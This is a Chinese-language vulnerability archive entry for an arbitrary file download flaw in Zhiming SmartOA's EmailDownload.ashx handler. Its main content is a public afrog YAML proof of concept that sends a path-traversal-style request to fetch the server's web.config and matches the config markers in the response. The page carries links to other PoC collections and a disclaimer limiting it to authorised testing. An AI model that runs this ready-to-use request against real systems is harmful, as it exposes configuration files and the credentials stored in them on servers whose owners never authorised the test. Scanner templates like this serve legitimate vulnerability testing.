---
title: 'smartoa-emaildownload-file-read: 智明 SmartOA EmailDownload.ashx 任意文件下载漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 智明SmartOA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/smartoa-emaildownload-file-read.yaml
biupoc_url: https://poc.biu.life/ti/E2VKvp_G4-73vHZZ8g23j78T3OcSZ2-Uuqt-DLNdNqEcX-wXw_S4-3PbHJ7XU--GjqZMSxzN1pvpjVopSwaGAG6uyBzx_z7HrCNbH1h9i_vcCxHOgoyljn7Kpbxi89A_DUZaxCxdOKCjcIPTZg
references:
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E6%99%BA%E6%98%8E%20SmartOA%20EmailDownload.ashx%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%99%BA%E6%98%8E-SmartOA-EmailDownload.ashx-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://avd.aliyun.com/detail?id=AVD-2022-1343458
- https://security.zone.ci/aliyun/ali_nonvd/243465.html
- https://www.saury.net/poc-navigation
- https://cn-sec.com/archives/1661625.html
- https://github.com/Threekiii/Awesome-POC
- https://cve.imfht.com/poc_detail/e11f1baa678140b976cba82160e290740bb31820?lang=en
---

# smartoa-emaildownload-file-read: 智明 SmartOA EmailDownload.ashx 任意文件下载漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/E2VKvp_G4-73vHZZ8g23j78T3OcSZ2-Uuqt-DLNdNqEcX-wXw_S4-3PbHJ7XU--GjqZMSxzN1pvpjVopSwaGAG6uyBzx_z7HrCNbH1h9i_vcCxHOgoyljn7Kpbxi89A_DUZaxCxdOKCjcIPTZg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：智明SmartOA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

智明 SmartOA EmailDownload.ashx文件存在任意文件下载漏洞，通过漏洞可下载服务器上的敏感文件，查看敏感信息app="智明协同-SmartOA"

## PoC

```yaml
id:  smartoa-emaildownload-file-read

info:
  name: 智明 SmartOA EmailDownload.ashx 任意文件下载漏洞
  author: zan8in
  severity: high
  description: |
    智明 SmartOA EmailDownload.ashx文件存在任意文件下载漏洞，通过漏洞可下载服务器上的敏感文件，查看敏感信息
    app="智明协同-SmartOA"
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E6%99%BA%E6%98%8EOA/%E6%99%BA%E6%98%8E%20SmartOA%20EmailDownload.ashx%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html

rules:
  r0:
    request:
      method: GET
      path: /file/EmailDownload.ashx?url=~/web.config&name=web.config
    expression: response.status == 200 && response.body.bcontains(b'<configuration>') && response.body.bcontains(b'<appSettings>')
expression: r0()
```

独立文件：[`pocs/2025/2025_smartoa-emaildownload-file-read-智明-smartoa-emaildownload-ashx-任意文件下载漏洞.yaml`](../../pocs/2025/2025_smartoa-emaildownload-file-read-智明-smartoa-emaildownload-ashx-任意文件下载漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/smartoa-emaildownload-file-read.yaml
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E6%99%BA%E6%98%8E%20SmartOA%20EmailDownload.ashx%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%99%BA%E6%98%8E-SmartOA-EmailDownload.ashx-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://avd.aliyun.com/detail?id=AVD-2022-1343458
- https://security.zone.ci/aliyun/ali_nonvd/243465.html
- https://www.saury.net/poc-navigation
- https://cn-sec.com/archives/1661625.html
- https://github.com/Threekiii/Awesome-POC
- https://cve.imfht.com/poc_detail/e11f1baa678140b976cba82160e290740bb31820?lang=en
